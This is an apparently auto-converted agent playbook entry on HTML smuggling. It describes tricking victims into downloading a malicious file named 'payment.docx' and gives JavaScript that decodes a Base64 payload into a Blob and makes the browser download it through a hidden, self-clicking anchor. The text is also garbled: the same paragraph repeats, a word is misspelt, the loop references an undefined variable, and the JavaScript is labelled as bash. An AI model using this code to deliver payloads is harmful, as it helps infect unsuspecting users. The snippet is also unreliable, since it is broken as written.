---
id: challenge-html-smuggling-de7fdf
name: html smuggling
description: Attackers can use anchor tag to invite victim to download a malicious file as below. When clicking, the malicious file is downloaded as the name “payment.docx”. Alternatively, attackers can also use JavaScript, then let browsers to download a malicious file when loading the page, or invite victim to click download button.
category: pwn
triggers: [html smuggling, general, unknown, html, smuggling]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-fe996487cff1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# html smuggling

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-fe996487cff1.json` (`TECH-12416DE28EA0632C`)
**Source validation:** `imported`

## When to use

- html smuggling
- general
- Unknown

## Steps

### 1. Exploitation

Attackers can use anchor tag to invite victim to download a malicious file as below. When clicking, the malicious file is downloaded as the name “payment.docx”. Alternatively, attackers can also use JavaScript, then let browsers to download a malicious file when loading the page, or invite victim to click download button. Documented artifact: Cliek Here

### 2. Exploitation (command 2)

Attackers can use anchor tag to invite victim to download a malicious file as below. When clicking, the malicious file is downloaded as the name “payment.docx”. Alternatively, attackers can also use JavaScript, then let browsers to download a malicious file when loading the page, or invite victim to click download button. Documented artifact: var a = document.createElement('a'); a.download = 'malicious_doc.docx'

### 3. Using JavaScript Blob

By using blob, attackers can let victim to download a malicious file while obfuscate its content by encoding/decoding malicious code.

```bash
// Decode Base64 encoded malicious code
var malBase64 = '';
var malBinStr = window.atob(malBase64);
var malLen = malBinStr.length;
var malBytes = new Uint8Array(malLen);
for (var i = 0; i < malLen; i++) {
	malBytes[i] = malBin.charCodeAt(i);
}

// Create a blob
// 'octet/stream' allows any file types.
var malBlob = new Blob([malBytes.buffer], {type: 'octet/stream'});
var malUrl = window.URL.createObjectURL(malBlob);

// Create a downloadable anchor (automatically download)
var a = document.createElement('a');
a.style.display = 'none';
a.href = malUrl;
a.download = 'mal.py';
document.body.appendChild(a);
// this anchor will be clicked automatically.
a.click();
document.body.removeChild(a);
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
